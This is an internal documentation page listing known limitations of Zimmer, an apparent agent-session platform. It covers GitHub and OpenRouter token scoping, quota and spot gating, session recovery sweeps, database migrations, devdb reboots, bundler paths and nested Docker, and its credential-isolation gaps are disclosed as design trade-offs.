- **A `${GH_TOKEN}` in an MCP config.** The agent-surface interpolator resolves it from the worker's
  environment at `air prepare`, which is still the long-lived token. Only the session process's own
  `GH_TOKEN` is replaced.
- **Anything that read `$GH_TOKEN` at spawn and is not `git` or `gh`.** A script calling `curl` with
  it holds a token that dies after an hour. `git` and `gh` read the refreshed credential file.
- **An explicit `GH_TOKEN=… gh …` inside a session.** The `gh` shim replaces it with the session's
  own token while the credential file exists.
- **Other repositories.** With the default `repository` scope, a session's token reaches its own
  repository only: `gh` against a sibling repository fails, and the `public-github-write-guard` hook
  cannot read another repository's visibility. Name the agent root in
  `ZIMMER_GITHUB_APP_SESSION_INSTALLATION_SCOPE_ROOTS` to give its sessions every repository the owner's
  installation covers, or set `ZIMMER_GITHUB_APP_SESSION_REPOSITORY_SCOPE=installation` to give it to
  every session. There is nothing in between: a token cannot be limited to a chosen few repositories.
- **The repository a session was created against.** A token is minted for the repository recorded on the
  session, not for wherever `origin` points. A session that repoints `origin` to its own fork mid-way
  keeps a token for the original repository.
- **Forks of a session on a listed root.** A forked session records no agent root, so it gets none of
  the root's `installation` scope, further owners or Dependabot alerts access.
- **Other owners.** A session reaches another owner's repositories only when the operator lists that
  owner in `ZIMMER_GITHUB_APP_SESSION_EXTRA_OWNERS` and the App is installed there. Such a token covers
  the App's whole installation on that owner, whatever the repository scope. An owner without an
  installation has no fallback to the long-lived map. A cross-owner `gh` call has to name its
  repository (`-R`, `GH_REPO`, a URL, or a `gh api repos/...` path); the shim does not follow `gh`'s
  own preference for an `upstream` remote.
- **Authorship.** PRs, comments and labels are authored by `<app-slug>[bot]`. Anything that
  trusts or filters by author has to know that login first.
- **Warm processes.** The warm process pool is off while the switch is on, so router sessions start
  cold.
- **The backend.** Pollers, `GithubCli` and `GithubSearchService` stay on the long-lived token,
  which the backend is allowed to hold. So does the stored `gh auth login` credential on the box,
  which a session running as the same user can still read from disk.
- **Sessions share a uid without `ZIMMER_SESSION_UID`.** Every session then runs as the same user,
  so a session that goes looking can read another session's credential file under
  `~/.zimmer/github-app-credentials/`, including one with `installation` scope. Each token is scoped and short-lived, but the files are not
  isolated from one another. With per-session uids each session's directory is its own uid's.
- **Isolated sessions do not get the stored login.** With `ZIMMER_SESSION_UID`, a session whose mint
  failed (`on_with_fallback`) or that has no App token falls back only to a seeded `GH_TOKEN` for
  its owner. The worker's `gh auth login` is not shared, so without a seeded token it has no GitHub
  credential at all, and its timeline says so.
- **The private key is in the store, not in a KMS.** The worker reads it to sign each App JWT. A
  KMS-held key that only signs would keep it out of the worker's memory too.

### What short-lived Pi keys do not cover

- **A leaked key is good until the turn ends.** A key copied out of a running turn can spend up to
  `PI_OPENROUTER_SESSION_KEY_LIMIT_USD` (default $20) until the session leaves `running`, or until
  the expiry passes if Zimmer cannot revoke it. The cap is the bound, not the clock.
- **A turn longer than the TTL loses its key.** A turn that outlives
  `PI_OPENROUTER_SESSION_KEY_TTL_HOURS` (default 24) fails with OpenRouter's 401, which Pi
  classifies as terminal. Raise the TTL if turns run that long.
- **A turn that needs more than the cap stops.** OpenRouter refuses the key at its limit, and the
  turn ends at a Pi quota wall. The cap applies per spawn, so a resume gets a fresh one.
- **Spend is attributed only on a successful revoke.** `usage_usd` is OpenRouter's `usage` at the
  moment the key is deleted. A key that expires at OpenRouter before Zimmer reaches it, or that is
  deleted after OpenRouter has already dropped it, records no spend.
- **Redaction is by shape only.** Zimmer never stores a minted key, so the known-values tier of
  `TranscriptRedactor` cannot match one. The `sk-or-v1-` shape pattern is what redacts it, and it
  would miss a key that OpenRouter issued in some other format.
- **A provider key already in the spawn environment wins.** If the clone's own env file holds
  `OPENROUTER_API_KEY`, or an extension contributes it, that value is used as-is and nothing is
  minted. It comes from encrypted `mcp_secrets` or the repository, not from the store, so the
  invariant is not what it breaks. It does mean `on` does not guarantee that every Pi turn runs on a
  minted key.
- **Flag on with an unreadable management key means the long-lived key.** Enablement needs both, so
  a store that cannot be read, or a deleted management key, puts Pi back on the long-lived key.
  Every such spawn is reported (`pi-session-key-not-configured`), but it is not refused.
- **Rows are kept.** There is one `pi_provider_keys` row per Pi spawn, and nothing prunes revoked
  rows yet.
- **Not exercised against live OpenRouter in CI.** The client and the lifecycle are tested against
  a local fake of `/api/v1/keys` built from OpenRouter's published API reference.

---

## A store value that is not valid UTF-8 is refused

`GcpClient` decodes a `base64url` envelope and then requires the result to be valid UTF-8, refusing
it otherwise — the name reads as `Unresolved` and the Connectors banner lists it under *Held but not
served*.

This is a deliberate narrowing rather than an oversight: a `${VAR}` becomes an environment variable,
and Zimmer handles those as UTF-8 strings throughout — `ParameterStore::Resolver.from_env` already
switches the whole store off rather than serve bytes that are not. A genuinely binary credential
(raw key material, a PKCS#12 blob) therefore cannot be carried by this store, and would need the
chain to grow a bytes-shaped path first.

---

## Connector status is configuration, not reachability

The Connectors page reads the same inputs a session spawn reads — a server's `${VAR}` values,
whether an OAuth flow applies, and the stored credential. It never contacts the MCP server itself.

A **Ready** badge therefore means "Zimmer has what it needs to connect", not "the remote host
answered". A server whose token is valid but whose host is down still reads Ready. Adding a real
reachability probe would mean an outbound request per server on every page view, against
third-party endpoints, on a page that exists to be glanced at.

---

## Authorizing from the Connectors page does not release a session parked on that server

The **Authorize** button on a connector row starts an OAuth flow with no session behind it. That
is the point — you no longer have to spin up a throwaway session to authorize a connector — but it
also means there is no session to resume, so `McpOauthResumeService` never runs for that flow.

If a session is sitting `failed` with `failure_reason: oauth_required` on the very server you just
authorized from `/connectors`, the credential is stored and every future spawn inherits it, but
that session stays parked. Releasing it still takes a click on its own OAuth banner, which takes
the already-have-a-credential branch: re-inject the token, clear the runtime's needs-auth cache,
and resume.

---

## The spot gate decides on a reading up to 15 minutes old

The gate compares each window's utilization against its target, and that utilization is the average of
the last `ClaudeAccountQuotaSnapshot` on file for every account in the pool. `ClaudeUsageSamplerJob`
reads every account every 15 minutes. Between samples the gate is deciding on numbers that may already
have moved, in either direction.

An account that cannot be read keeps its last reading in the average for as long as that lasts. That is
an account in **`needs_reauth`**, whose window is really draining while it waits for a person to
re-authenticate it, one whose token has expired with no refresh token, and one whose probe keeps
**failing**. The gate does not say how old those readings are. The
[quota history](/extend/rest-api/#quota-history) does: it has a `missed` row with the reason for every
interval that got no reading.

Two consequences worth knowing:

- **A burst can overshoot the target before the reading catches up.** Ten sessions started at once
  spend for up to fifteen minutes against a utilization figure taken before any of them existed. The
  concurrency limit is what bounds the damage — it is the reason the limit exists — but the target is
  a level the deployment crosses and then stops at, not a line it never passes.
- **A session counts against the limit only once it is `running`,** which happens after its clone and
  spawn. A burst that evaluates before any of it has started reads the same fleet size and can
  briefly exceed the limit. The next evaluation corrects it, and the jitter on a held session's
  re-check spreads the backlog out, but the limit is enforced per decision rather than held as a
  reservation.

---

## The gate decides on the pool, but a session spends against one account

The gate averages every account's utilization, weighted by plan size (`ClaudeAccountPool`), while a
session that starts spends against whichever account is serving. The pool moves to a spare when the
serving account has [under 15 minutes of runway](/auth/harness/#proactive-rebalancing) or, when that could
not be read in time, when the account is **refused**. So a pool comfortably under target can still start
a session onto an account with almost nothing left, which is answered by a rotation rather than by the
gate.

That is the intended trade. Deciding on the serving account alone meant one account at its cap held
the whole fleet while the rest of the pool sat idle, which is not what the pool is for. The cost is
that "under 80%" is a statement about the deployment's total headroom, not a promise about the next
session's first API call.

A second consequence: an account in `needs_reauth` is averaged in, so its headroom counts toward
running work Zimmer cannot yet route to it. That is deliberate — the window keeps draining while the
account waits for a human, and treating it as spent would make the pool figure lurch every time an
account dropped out — but a pool where most accounts need re-authentication will read roomier than
the accounts actually serving.

---

## `active_session_count` on quota snapshots has no reader

`QuotaSnapshotService` records the running-session count on every snapshot, and nothing reads it:
`ClaudeUsageRateService`, which divided utilization by session-hours, was deleted with the forecast.
The column is kept because it can only be captured at write time — a reading taken today cannot be
attributed to a fleet size tomorrow — so it remains available as history for any future metric. It is
dead weight until then.

---

## Rebalancing is tuned by environment variable, not from /inference

`AccountRebalanceJob`'s thresholds, its off switches and the plan size table are
[environment variables](/auth/harness/#proactive-rebalancing). They pass through `config/deploy.yml`, so
changing one takes a deploy; there is no form field or MCP action for them, and /inference prints a
threshold only in the states it decides.

## Rebalancing measures idleness from transcript activity

The idle window is measured from the newest `last_timeline_entry_at` across Claude Code sessions,
which the transcript poller moves as a session's transcript grows. A request that writes no
transcript entry on a session (a quota probe, for one) does not count as activity, so a switch an
hour after the last transcript entry can still throw away a cache that some side request warmed.

## A quota wall rewrites every Claude Code account's priority

Each quota rotation and each rebalance rewrites `priority` from `ClaudeAccountRanking`, so a priority
set by hand lasts only until the next one. There is no way to pin an account's position. A manual
switch, from /inference, the iOS app or a session's `switch_inference_account`, holds off rebalancing
(except leaving an account that is about to run out) for 24 hours (`AccountRebalanceService::MANUAL_HOLD`); after that the pool may move again. Choosing
the account that is already current starts no hold.

## A Codex turn left on the old account can undo a manual switch

A switch moves the pool, but a turn already running stays on the account it started with. For Claude
Code a limit that turn hits is
[charged to the account it ran on](/auth/harness/#a-wall-is-charged-to-the-account-the-turn-ran-on).
Codex sessions share one credential file, so a session's recorded identity does not prove which account
its turn was using. If a Codex turn hits the old account's limit more than 60 seconds after a switch
(`AccountRotationService::COLLAPSE_WINDOW`), Zimmer reads it as the new account's limit, marks that one
`quota_exceeded` and moves the pool to a third. Switch again once the long turns have finished.

## Plan sizes are nominal

`ClaudePlanSize` counts the 5x Max plan as a quarter of the 20x one on both windows, because that is what
the plans are called. Two things about it have not been checked against real accounts:

- **The tier strings a mixed pool reports.** The table lists `default_claude_max_20x` and
  `default_claude_max_5x`. The field describes the organization, so a team seat may not be described
  correctly by it. A tier the table does not list, or that was never reported, counts as full size, and
  /inference says so on that account.
- **The weekly ratio.** It may differ from the 5-hour one, which is why they are separate numbers.

If either is wrong for a deployment, `CLAUDE_PLAN_SIZES` corrects it with a deploy. Until then a small
account of an unknown tier is treated as a large one: ranked by percentages and averaged at full weight.

## The runway is as coarse as Anthropic's counters

An account's runway divides what it has left by how far the current account's counters moved in the last
30 minutes. The counters are read every 15 minutes, or every 5 on a smaller plan, and they move in
coarse steps. So a burst that starts between two readings is not in the figure yet, and an account can
still hit its limit before the pool has left it. The weekly counter often does not move at all in half an
hour, and then that window is judged on its percentage.

## A held spot session has exactly one thread back to life

`SpotSessionHold` defers by re-enqueueing `AgentSessionJob` with a delay, and that single delayed
GoodJob row is the *only* thing that ever restarts the session. GoodJob persists it, so it survives
a worker restart or a deploy — but if it is discarded (retries exhausted on an unrelated exception,
a manual queue purge, a failed deserialization), the session sits in `waiting` indefinitely with a
banner whose "next check" time is permanently in the past. `DeploymentRecoveryJob` will not pick it
up: that only claims sessions carrying `metadata["paused_by"] == "recovery"`, which a held session
does not have.

`SpotHoldSweepJob` is what closes it — the sweep for `waiting` sessions whose `spot_hold_retry_at`
is well past that this entry used to ask for. What remains is latency, not permanence: the backoff
on consecutive holds widens the window in which a broken chain goes unnoticed, so a session pinned
at the one-hour ceiling can be up to an hour past its promised re-check before `spot_hold_retry_at`
says so, plus `SpotSessionHold::OVERDUE_GRACE` and a sweep tick on top.

---

## Pulling a held turn forward cannot see a job that is mid-execution

`Sessions::StartNow` is the one owner of "start this waiting session now", and its whole job is to
avoid a second turn: a held session's turn is already queued on a delayed `AgentSessionJob`, so it
**reschedules** that job rather than enqueuing another. It finds the job with
`finished_at: nil, performed_at: nil` — and that second clause is the gap. A job a worker has just
picked up but which has not yet moved the session out of `waiting` (it is still inside the archived,
pause and gate guards, with `session_id` still blank) reads as *nothing queued*, so a session that
has never run falls to the enqueue branch and can end up with two turns.

`AgentSessionJob`'s concurrency guard covers the overlap while the first job holds `running_job_id`;
nothing covers the case where it has already let go. The window is milliseconds wide per session and
the guard is real, so a single **Start now** or a single promotion almost never hits it.

What changed the shape of the risk rather than the risk itself is
[#423](https://github.com/tadasant/zimmer/issues/423): a trigger's scheduling-class change now
releases every session it promotes, so the same mechanism is pointed at a whole backlog at once —
and the population it is aimed at is exactly the one where dozens of `AgentSessionJob`s are cycling
through the gate continuously. The chance that at least one of *N* sessions sits in that window
scales with *N*. Closing it properly means `StartNow` reading a job that is on a worker as *a turn
is coming* rather than as *nothing is queued*, which is a change to the meaning of its queue read,
not a guard.

---

## A stranded `waiting` session is only rescued if it never started

`StalledStartSweepJob` closes the case that stranded production session 10426 for three days: a
session created, queued, and then left in `waiting` because the one `AgentSessionJob` carrying its
first turn was lost. Its population is deliberately narrow — `waiting`, no `session_id`, a prompt to
run, nothing queued in GoodJob, none of the markers that mean "asleep on purpose" — because that is
the one shape whose repair is unambiguous: run the job creation would have run.

Three neighbours are **not** covered.

- **A session that has already run.** With a `session_id` there is a conversation and a clone, so
  re-running the start job would re-clone underneath it. Those come back through
  `metadata["paused_by"] = "recovery"` and the two recovery sweeps — and a session that reaches
  `waiting` without that marker and without a hold, a pause, a park or an armed wake is stranded
  with nothing looking for it. `Session#continue_nudge_on_refresh?` is the manual door: a human
  pressing **Refresh** sends it the continue nudge.
- **A session with no prompt.** That is not a lost job: `POST /api/v1/sessions` enqueues nothing
  when the caller sends no prompt, deliberately, and the session waits in `waiting` for a follow-up.
  Starting one would run an agent nobody asked for. (A clone-only session created in the web UI is
  a different thing again — `SessionsController` creates it `needs_input`, so it is out of the
  population by status. A clone-only setup job that is lost is not repaired by anything.)
- **The enqueue itself.** The attachment-copy failure paths in `SessionsController#quick_prompt`
  and `#chat_bubble` create the session with `skip_enqueue: true` and then raise before reaching
  `AgentSessionJob.enqueue_new_session`. The human gets a flash message and the row is now rescued
  within ~10 minutes rather than never — but the honest fix is for the create to be undone, or the
  enqueue to happen, on that path.

A turn this sweep restarts **does** carry its attachments, and that is worth stating because it does
not come for free: `AgentSessionJob` receives images and files only as job arguments, and the
replacement job is built from scratch rather than inherited. `Sessions::StartNow` — which is also
what the Ranked view's **Start** entry and a promote to priority use — re-reads them from the durable
volume, where they sit keyed by session id, and the session's log line names what the turn is
carrying. Two things are deliberately left out of that replay: an image whose media type cannot be
sniffed from its own bytes, which is dropped rather than guessed at, and any attachment a **queued
follow-up** already owns — both kinds live in the same per-session directory, so a screenshot
attached to a message somebody queued for later is not smuggled onto the turn before it.

The session page's **Restart from scratch** button is a different door, and it carries them too. It,
`POST /api/v1/sessions/:id/restart` and MCP `action_session`'s `restart` all run
`Sessions::RestartFromScratch`, which clears `session_id` and builds the replacement job itself
rather than going through `Sessions::StartNow`, and reads `Sessions::FirstTurnAttachments` before it
enqueues ([#746](https://github.com/tadasant/zimmer/issues/746)). Replaying is deliberate rather than
incidental: a restart from scratch throws the conversation away and re-runs the session's *original*
prompt, so the attachments that turn was created with are exactly what the replacement turn needs.
The read never raises — this is a path taken only when something has already gone wrong, and a
storage tree that cannot be read costs the attachments, never the restart.

Two recovery paths reach the same reader ([#789](https://github.com/tadasant/zimmer/issues/789)).
`SpotSessionHold`'s stalled-hold re-arm builds a first turn from nothing whenever the hold it repairs
was a deferred *start* on a session with no `session_id`, and now carries that turn's attachments
across with its prompt — which is what its log line had been claiming. `McpOauthResumeService`
replays the stored prompt once the last OAuth flow completes, and carries them too, but only when the
session's transcript is still empty. That gate is the one asymmetry with the restart doors, and it is
load-bearing: `oauth_required` is a `PRE_PROMPT_FAILURE_REASONS` member, yet it is also set on
sessions that have run for hours — by **Edit MCP servers** and **Edit plugins** when a human adds an
OAuth server mid-run, by `AgentSessionJob`'s follow-up branch, and by its post-spawn MCP-failure
classifier. On such a session "everything on the volume" includes attachments earlier turns already
consumed, so replaying them would put the first turn's screenshot on a much later one. The resume
Zimmer re-queues for one of those sessions picks the existing conversation back up rather than
replaying the prompt, so there is no turn there to put an attachment on in any case.

A re-armed spot-hold **resume** recovers its attachments from the other direction: it must not read
the volume, because on a resume the volume holds every attachment the session has ever received, so
the descriptors `hold!` was handed are written onto the hold record beside the prompt and replayed
from there ([#890](https://github.com/tadasant/zimmer/issues/890)). What that does not reach is a
hold recorded before those keys existed, which comes back with its prompt and without its
attachments exactly as it did — the same shape as a pre-`spot_hold_prompt` hold coming back on a
recovery nudge, and it drains as the stranded population does. Nor does it reach a descriptor whose
bytes have since been reaped off the volume: the replay confirms each file is still there and drops
the ones that are not, because handing the adapter a path that is gone fails the *spawn* rather than
costing an attachment, and a repair path must not be able to do more damage than the thing it
repairs.

The `start` branch's refusal to read the volume for a session that has already run costs one narrow
case, named rather than hidden. `McpOauthResumeService` gates its own attachment replay on a blank
*transcript* rather than a blank `session_id`, so it can put attachments on a new-session job for a
session that already has one; a held-then-lost job of exactly that shape is re-armed without them.
Its population is the intersection of four unlikely things, and reading the volume to cover it would
mis-attach on every other session that has run — the trade
[#789](https://github.com/tadasant/zimmer/issues/789) already made.

The prompt half of that gap is closed: a follow-up blocked on OAuth used to be dropped entirely,
because it existed only as its job's argument and the resume re-queued the session's *original*
prompt instead. The gate now hands the undelivered prompt back to the session as
`pending_follow_up_prompt` and the resume delivers that turn rather than replaying the first one
([#887](https://github.com/tadasant/zimmer/issues/887), and
[which prompt the resume delivers](/auth/mcp-oauth/#which-prompt-the-resume-delivers)). What it
still does not carry is that follow-up's *own* attachments — they were job arguments too, and
nothing records which of the files on the volume belonged to which turn, so putting the first
turn's screenshot on a later message is the mis-attachment the paragraph above refuses to make.
The session's timeline says when attachments were left behind.

Two things are **failed** rather than restarted, and both are the same trade — a `failed` row is on
the dashboard with a reason on it, a `waiting` one is on nobody's list. A session past
`MAX_RESTARTS` (3) attempts, because whatever is eating its start job is not something more
attempts will fix. And a session stalled longer than `MAX_STALL_AGE` (1 day), because by then the
turn is stale rather than late: session 10426's own PR was merged seven minutes after it was
spawned, so a sweep that found it on day three and simply started it would have run a merge gate
against an already-merged PR. The cost of that second rule is that a genuinely still-wanted turn
older than a day needs a human to press Restart — which is a thing they can now see, rather than a
row nothing was looking at.

---

## A backed-off hold can sleep past the moment it could have started

`SpotSessionHold` doubles the re-check interval on consecutive holds, up to an hour for a
utilization hold and half an hour for a fleet-cap one. The gate is only ever consulted at a
re-check, so a condition that clears early is not noticed until the next one: a session pinned at
the ceiling can sit `waiting` for up to an hour after the pool came back under its target, or up to
half an hour after a slot freed.

This is the deliberate cost of the fix, not an oversight. A flat interval makes the held population
an arrival rate that cannot fall when the deployment is struggling, and on 2026-08-20 that rate —
~80 held sessions re-checking every ~11 minutes — outran the `agents` queue's ability to service it
and grew a GoodJob backlog until it paged. The ceilings are chosen against how fast each condition
can actually clear (a pool window comes down over hours; a slot frees unpredictably, hence the
shorter one), the delay is visible as `spot_hold_retry_at` on the session's detail page, and a human
who wants a specific session now can make it priority.

What would close it properly is waking held sessions on the event rather than polling for it —
publishing a signal when a session ends or a window resets — which is a larger change than the
backoff and is not built.

---

## A spot session has no starvation escape, by design

While a window's non-reserved budget is spent, spot work waits — with no deadline and no override.
The pacing curve makes most waits short (a window merely ahead of pace is back inside it as the clock
moves), but a window whose budget is genuinely gone waits for the rollover, and a week's budget spent
early holds a queue for a long time. That is the behaviour the deployment asked for: the reserve is
what protects priority work, and spending it would defeat the point.

The levers, when one piece of work genuinely cannot wait, are per-session rather than global: promote
that session to priority from its hold banner, or lower the priority reserve on `/inference`. `/inference`
shows the held state, the reason, and how many dollars are left the whole time, so a queue waiting on
a window is visible rather than mysterious.

---

## Quota capacity in dollars is an estimate, not a measurement

`QuotaCapacityCalibrator` divides Zimmer's own Opus-denominated spend over a window by the pool's
average utilization of it, weighted by [plan size](#plan-sizes-are-nominal). Three approximations ride
along: Zimmer's ledger is list-price spend read
from transcripts while Anthropic's counter is its own accounting of the same calls; "the last five
hours of spend" is not exactly "the spend inside each account's own five-hour window", because
accounts reset at different moments; and spend from a transcript Zimmer could not read is missing
from the numerator but present in Anthropic's counter.

The figure is smoothed rather than trusted point to point, every surface labels it an estimate, and
the gate degrades to reasoning in percentages when no usable estimate exists rather than pretending.
But "$412 of spot budget left" is a model output, not a bill, and should be read as one.

---

## The genesis backfill runs in one transaction

`AddGenesisToSessions` does an `add_index` plus four full-table `UPDATE`s — one of them looped up to
ten times over a self-join — inside a single migration transaction, holding a lock on `sessions`
throughout. The lineage passes also filter on `metadata::jsonb->>'forked_from_session_id'`, for which
there is no index. On a small deployment this is a second; on a large `sessions` table it is a
write-blocking pause. It was left transactional
deliberately — a half-applied backfill would leave rows classified by nothing — but a deployment
with a large table should expect the lock.

---

## `sessions.transcript` is the one `json` column left

`config`, `mcp_servers`, `mcp_server_env`, `mcp_server_headers` and `metadata` are `jsonb`, which is
what every other JSON column in the schema is. The conversion took three deploys, described under
[retyping a column](/operate/deploying/#retyping-a-column-the-shadow-takes-the-old-name).

`transcript` is deliberately staying `json`: it is a single opaque blob, never queried by key,
routinely multiple megabytes, and `jsonb` would cost more to write for a document that size. If it
moves it should move out of the row entirely ([#714](https://github.com/tadasant/zimmer/issues/714)).
So the schema still has one `json` column, and that is the intended end state.

Tracked in [#847](https://github.com/tadasant/zimmer/issues/847).

---

## The spot gate holds turns, but not queue position

`SpotSessionHold` gates every turn that would spend Claude quota — a first start, a fired wake
trigger, a follow-up, a poller message, a restart — so while a window sits at its target a
spot-designated session cannot run without being promoted to priority. What it does **not** consult
is `precedence`. The gate answers "is there headroom?", not "is this session next": once the window
falls back below its target, whichever held session's re-check fires first runs, even if it sits at
the bottom of the ranked queue and a hundred higher-ranked sessions are still asleep. Precedence
decides the order in two narrower places — the ceiling sweep's resumes (`SpotSessionPause#rank`) and
the fleet-maintenance session the `quota_available` event spawns — and nowhere else.

The practical effect is that the ranked queue is an ordering over *recovery*, not an admission
queue. A spot session already in flight (one with a wake armed, or a follow-up queued) re-enters
whenever its own timer says so.

Two things still pass the gate, both deliberately: `clone_only` (sets up a clone, spawns no agent)
and `resume_monitoring` (re-attaches to a process already running). Neither spends anything.

One narrow edge comes with returning a refused turn to `waiting`. If the job that reached the gate
had just superseded a dead job whose CLI process was somehow still alive, the session goes dormant
while that process keeps running — and both sweeps that would have noticed
(`CleanupOrphanedSessionsJob#recover_running_orphans` and `SpotSessionPause.pausable_sessions`) scan
`status: running` only, so nothing looks at it until the hold's re-check fires. The gate does not
terminate processes; `SpotSessionPause` is the half of the policy that does.

---

## Genesis backfill cannot recover what was never recorded

The migration that added `sessions.genesis` reconstructs it from `metadata->>'source'`, the
trigger's condition types, and the lineage edge. The new-session form and the REST API never
stamped anything, so pre-migration rows from those two paths are indistinguishable and land on
`unknown` — which classifies **priority**. Old automated work created over the API therefore reads
as priority until it is archived. The failure mode is "runs anyway", which is the right way round,
but the historical counts on the Settings page are not a reliable census of what was automated.

---

## A gate decision appended to the JSON ledger archive never reaches the table

The gate ledgers' JSON files in `tadasant/tadasant-internal` are a frozen archive, and nothing in
Zimmer reads them on a schedule. Each import from them is a
[one-time post-deploy task](/operate/deploying/#one-time-post-deploy-tasks) that reads the archive
once and never again. A gate that falls back to appending its decision there because
`record_gate_decision` errored has written a decision that `search_gate_decisions` will not return
until someone ships another task for it. This has happened once. 52 entries were appended after
the first import, and the 50 that no gate had also recorded live were invisible for a week.
[`ImportGateDecisionsAppendedAfterTheLedgerImport`](/operate/gate-decisions/#the-appends-the-first-import-missed)
is the task written to import them. The archive has had no appends since 2026-09-03.

---

## A zombie WebSocket is not detected on PWA reopen

`stream_visibility_recovery_controller.js` decides whether a reopened page missed anything by
asking `consumer.connection.isOpen()`, which reads `webSocket.readyState`. A socket the browser
never reports as closed — the server went away, or the OS suspended the connection without
tearing it down — still reads as open, so the controller leaves the page alone and does not
re-render it.

The page does not freeze: ActionCable's own connection monitor treats the connection as stale
after ~6s without a ping and reopens it, and `cable-reconnect` re-subscribes any stream source
that stays dark, so live updates resume on their own. Getting a dropped subscription back is itself
a trigger for the [backfill](/sessions/lifecycle/#the-reopen-backfill), so what was broadcast while
the page was away is recovered then. Until ActionCable notices, the page is behind.

This is much smaller than it was. When the dead-socket branch ended in a full page reload, a
false *positive* was the expensive mistake and the check had to be conservative:
`connection.monitor.connectionIsStale()` reads stale on every reopen (a frozen page receives no
pings), so adding it would have reloaded every time — the bug the check was written to avoid.
Now that the branch backfills in place, a false positive costs one GET and a few DOM swaps, so
that trade is worth revisiting. It has not been, because on the case that actually matters — iOS
suspending the app — `isOpen()` already reports the socket as closed. A bfcache repro measured
exactly that: socket closed at the moment of restore, every time. The zombie socket is the
residual case, not the common one.

---

## Nothing notices a stopped `devdb` until the next deploy

([#419](https://github.com/tadasant/zimmer/issues/419) — the deploy is now the recovery path on both
destinations; what is left is that nothing else is)

First, the thing that is **not** a limitation, because it keeps being written down as one: no manual
`kamal accessory boot devdb -d production` is owed. Bare `kamal deploy` does not boot accessories,
which is a true Kamal fact, but neither destination deploys with bare `kamal deploy`.
`deploy-staging.yml` runs `kamal accessory boot all -d staging` and the companion repo's
`zimmer-deploy-prod.yml` runs `kamal accessory boot all -d production`, each immediately before its
deploy, unconditionally. An accessory the destination declares gets created by the deploy.

Nor is a stopped `devdb` unrecoverable any more. `kamal accessory boot` is idempotent by *existence*,
not by health: it runs `docker ps -a` per host and skips any host where a container is already there,
and a **stopped** container is still there. Docker's own `--restart unless-stopped`, which is what
Kamal boots accessories with, covers a crash or a daemon restart, and deliberately does *not*
restart a container that was stopped — that exception is what `unless-stopped` names. So booting
alone skips right over one, which is why both destinations now **reboot** `devdb` rather than booting
it, and why re-running the deploy is the recovery path:
[#1054](https://github.com/tadasant/zimmer/pull/1054) added `kamal accessory reboot devdb -d staging`
to `deploy-staging.yml`, and
[tadasant/tadasant-internal#2715](https://github.com/tadasant/tadasant-internal/pull/2715) added
`kamal accessory reboot devdb -d production` to `zimmer-deploy-prod.yml`.

`reboot` is destructive by design — registry login + `docker image pull` + stop + `docker container
prune --filter label=service=zimmer-devdb` + boot — and is therefore scoped to `devdb` alone, on both
destinations. `devdb` is the one accessory declared with no `volumes:` key, holding nothing but
scratch `zimmer_dev_<clone>` databases that `bin/agent-dev` recreates from `schema.rb`. Staging's `db`
holds staging's own data on `zimmer_pgdata`, `redis` holds `zimmer_redisdata`, and widening that one
word to either of them, or to `all`, would take a live service down mid-deploy and move it along its
moving image tag unreviewed. Two tests in two repositories hold that word: this repo's
`test/config/devdb_accessory_test.rb` fails the build if the name rebooted by `deploy-staging.yml` is
ever an accessory that declares a volume, or if production's `devdb` ever gains one, and the companion
repo's `scripts/test-devdb-reboot-scope.sh` fails *its* build if `zimmer-deploy-prod.yml` ever reboots
anything else.

Two costs come with it, both deliberate, on both destinations. The pull is unconditional and raises,
so a deploy now depends on `postgres:16` being pullable — a Docker Hub outage or rate-limit fails the
deploy, loudly, where before it would have been skipped over. And the scratch Postgres follows that
moving tag, patch release by patch release, where staging's `db`, and `redis` on both, stay on
whatever was pulled when they were first created.

The residual gap is that a deploy is the *only* thing that notices. Neither destination
health-checks `devdb` and nothing alerts when it stops, so a `devdb` that goes down mid-session stays
down until the next deploy, and the session that hit it sees only `bin/agent-dev`'s preflight failing
to find Postgres at `zimmer-devdb:5432`. A session cannot repair it either: no host Docker socket is
mounted into the worker, deliberately, since the host socket is root-equivalent
(`test/config/nested_docker_switch_test.rb` asserts its absence for both destinations and with the
nested-Docker switch either way). So the only daemon a session can reach is the worker's own
[nested one](/operate/nested-docker/), which cannot see host accessories, and with nested Docker off,
none at all ([#409](https://github.com/tadasant/zimmer/issues/409)). There is no root either.

How long "until the next deploy" is differs by destination, and staging has the worse end of it.
Production is deployed on every image publish, so any merge to `main` that builds an image recovers
it without anyone deciding to. Two caveats on that: a docs-only merge publishes no image
(`release-image.yml` carries `paths-ignore: ["**/*.md", "docs/**"]`), and the deploy is triggered by a
`repository_dispatch` that `release-image.yml` sends best-effort — it is skipped when the dispatch
repo or token is unset, and a non-2xx only warns, so a publish does not guarantee a deploy.
`Deploy staging` is `workflow_dispatch`-only, so a stopped staging `devdb` stays down until somebody
dispatches a deploy.

---

## A clone sharing the image's bundle cannot install a gem into it

This is the residue of [#410](https://github.com/tadasant/zimmer/issues/410), a larger limitation that is gone. `BundleInstallJob` used to write
`.bundle/config` before the gems it named existed, so an install interrupted partway (a deploy, a
SIGTERM) left the clone pinned to a half-populated `vendor/bundle` — and every Ruby command in it
died with `Bundler::GemNotFound`, listing gems that are plainly installed in the image. The job now
writes that config last, only after `bundle check` confirms the bundle is complete, and it retries
instead of discarding, so an interrupt leaves a clone that is *not installed yet* rather than one
that is broken. See [Background jobs](/operate/background-jobs/).

What remains is the cost of the fast path. When a clone's `Gemfile` and `Gemfile.lock` are
byte-identical to the ones the image was built from — the common case for a clone of this repo —
the job skips the install entirely and points `.bundle/config` at the image's `/usr/local/bundle`,
which already holds every gem in the lockfile. That saves ~300 gem downloads and ~380 MB per clone.
But `/usr/local/bundle/ruby/<version>/gems` is root-owned, and a session runs as `rails`, so the
moment a checkout *changes* the Gemfile, `bundle install` fails with a permission error naming a
path that has nothing to do with the repository.

The recovery is to give the clone a bundle of its own, and `bin/agent-dev` does it for you.
The order matters, because a `BUNDLE_PATH` in `.bundle/config` outranks the environment:
unpin, install, then pin. Pinning first and failing the install second leaves the clone on an
empty `vendor/bundle` — the wedge above, rebuilt by hand.

```bash
bundle config unset --local path
BUNDLE_PATH=vendor/bundle bundle install
bundle config set --local path vendor/bundle
```

An agent that adds a gem and runs a bare `bundle install` sees the permission error first. It is a
loud, specific failure with a one-line fix, which is why it is preferred to re-vendoring 380 MB into
every clone on the chance that one of them will add a gem.

---

## Nested Docker depends on a global, invisible Docker flag

The worker's nested-Docker mode (`ZIMMER_NESTED_DOCKER=1`) cannot start a single container
without `features.time-namespaces: false` in the host's `/etc/docker/daemon.json`. Docker puts
a `time` namespace in every OCI spec it creates and sysbox rejects it, so without the flag even
`docker run --runtime=sysbox-runc alpine echo hi` fails.

